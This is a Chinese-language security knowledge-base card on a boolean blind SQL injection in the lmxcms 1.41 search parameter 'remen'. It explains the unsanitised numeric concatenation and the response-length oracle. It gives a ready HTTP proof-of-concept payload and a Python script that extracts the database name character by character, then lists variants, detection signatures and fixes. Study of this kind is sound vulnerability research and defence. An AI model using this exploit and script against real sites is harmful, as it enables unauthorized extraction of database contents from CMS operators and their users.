---
id: web-generic-sqli-lmxcms-search-remen-boolean-length-blind
title: lmxcms 前台搜索 remen 数字型注入：if(ascii(substr(...))) 布尔条件 + 响应长度 oracle 盲注拖库
type: scenario
domain: web
path: web/generic/sqli
technique: lmxcms-search-remen-boolean-length-blind
aliases:
- lmxcms remen 注入
- Search&a=index 注入
- 响应长度盲注
- ascii substr 布尔 oracle
- 搜索参数注入
- lmx_product_data
tags:
- sqli
- php
- mysql
- blind
- boolean
- search
- numeric-context
- code-audit
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
affected_versions: lmxcms 1.41（原文审计版本；未给出修复版本/完整区间）
verification:
  verified_by: verifier-V827
  verified_at: '2026-11-15T19:27:39+08:00'
  notes: 已对照原文与截图核对：check() 中 keywords 经 delHtml、classid/mid 强转、remen 等未强转直接进 param（图19）；countDB SQL、remen=2 or (if(ascii(substr(database(),1,1))=0x6c,...))--+ 的 7973/5152 长度 oracle（图24/25）与 py 脚本（图26）均一致；--+ 注释 AND classid in(...) 的说明正确。按原文版本补设 lmxcms 1.41。dedup 其余候选均 new，非同链。未验证点：未复现，脚本为改写版。
---

## 一句话结论

lmxcms 前台搜索的 `check()` 只对 `keywords` 等做 HTML/关键词过滤，`remen` 等业务参数未经 `intval` 就写入 `$this->param`，最终在 `countDB()` 里拼成 `... AND remen=$remen ...`（无引号）；提交 `remen=2 or (if(ascii(substr(database(),1,1))=0x6c,1,0))--+` 可让搜索结果在「正常列表」与「空结果」间切换，按响应长度即可逐字符盲注出库名/表名/数据。

## 原理

- **参数收集**：`SearchAction::check()` 中 `$data = p(2,1,1)`（GET 取参、`addslashes`、`filter_sql` 关键词黑名单），`keywords` 经 `delHtml` 处理；`classid`/`mid` 做了 `(int)` 强转，但 `tem`、`field`、`time`、`tuijian`、`remen` 都是直接从 `$data` 赋值，没有类型转换。
- **SQL 拼接**：`searchCount()` 调用 `sqlStr()` 生成 where 条件，`countModel()` → `countDB($tab,$param)` 里 `$We=$this->where($param); $sql="SELECT count(1) FROM ".DB_PRE."$tab $We"`。`remen` 在 where 条件中直接以 `AND remen=$remen` 出现，未加引号，属于数字型上下文；`p()` 的 `addslashes` 对不含引号的 payload 无作用，`filter_sql` 只拦截 `count/create/delete/select/update/use/drop/insert/info/from` 等词，`if(ascii(substr(...)))` 不在黑名单。
- **布尔 oracle**：`2 or (if(ascii(substr(database(),1,1))=0x6c,1,0))--+` 中 `2` 为真，`OR` 后条件恒真/恒假取决于字符判断；条件为真时返回正常搜索结果页（文章环境约 7973 字节），为假时结果为空（约 5152 字节）。用 `--+` 注释掉后面的 `AND classid in(...)` 等条件。
- **为什么用十六进制**：`0x6c` 是字符 `l`（lmxcms 库名首字母），`0x6a` 是 `j`；避免引号被 `addslashes` 转义。字符集编码已知时可直接枚举 ASCII。
- **脚本化**：用 Python 循环位置 1-7、字符 80-179，按 `len(res.text) > 6000` 判断真假并拼接库名。

## 触发条件

- lmxcms 前台搜索功能可用（`m=Search&a=index`，带 `keywords` 与 `classid` 等必填参数）。
- `remen` 等参数未做整型/白名单校验即参与 where 拼接（文章审计版本 1.41）。
- 搜索结果页在条件真/假时返回长度有明显差异，可作为布尔 oracle。
- MySQL 支持 `if()`、`ascii()`、`substr()`，且 `--+` 注释可用。

## 利用步骤

1. 正常搜索一次（如 `keywords=c&classid=5&field=title&tem=index`），确认参数与返回页面大小。
2. 加入 `remen=2 or (if(ascii(substr(database(),1,1))=0x6c,1,0))--+`，对比响应长度确认为真；换成不匹配的 `0x6a` 确认为假。
3. 按位置与字符循环发送请求，用响应长度判定，拼出库名；随后按同样方式枚举表名、列名与字段值。
4. 也可把 `remen` 替换为 `tuijian`/`time` 等未经强转的参数尝试同类注入（文章提示其它参数可构造，未逐一验证）。

## PoC

```http
GET /index.php?m=Search&a=index&classid=5&tem=index&field=title&keywords=c&remen=2%20or%20(if(ascii(substr(database(),1,1))=0x6c,1,0))--+ HTTP/1.1
Host: target
```

条件为真时响应约 7973 字节，换成 `0x6a` 时约 5152 字节。

```python
import requests

url = "http://target/index.php?m=Search&a=index&classid=5&tem=index&field=title&keywords=c&remen=2 or (if(ascii(substr(database(),{},1))={},1,0))--+"
name = ""
for i in range(1, 8):
    for j in range(32, 127):
        r = requests.get(url.format(i, hex(j)))
        if len(r.text) > 6000:
            name += chr(j)
            break
print(name)
```

## 变体与关联

- 变体：`remen` 换成其它未强转的搜索过滤参数（`tuijian`/`time` 等）；条件函数可换 `substr`/`mid`/`regexp`/`like`。
- 变体：有回显/报错时改用 UNION 或报错注入；无长度差异时改用时间盲注。
- 关联：[[web-generic-sqli-boolean-blind-length-substr-intruder]]（布尔盲注通用流程，本卡为 CMS 搜索参数的具体实例与长度 oracle）；[[web-generic-sqli-like-clause-append-search]]（搜索 LIKE 拼接注入）；[[web-generic-sqli-lmxcms-insert-column-key-values-injection]]（同 CMS 的 INSERT 列名注入）。

## 检测与防御

- 修复：所有参与 SQL 拼接的过滤/排序列参数使用整型强转或字段白名单；条件用参数化查询；不要依赖 `filter_sql` 关键词黑名单。
- 检测：搜索请求中出现 `remen=`/`tuijian=` 等参数携带 `or`、`if(`、`ascii(`、`substr(`、`0x`、`--`；同一 IP 对搜索接口的高频字符枚举（响应长度规律性变化）。
- 防御：WAF 对数字型参数只放行数字/枚举值；限制搜索接口频率；数据库账号最小权限。
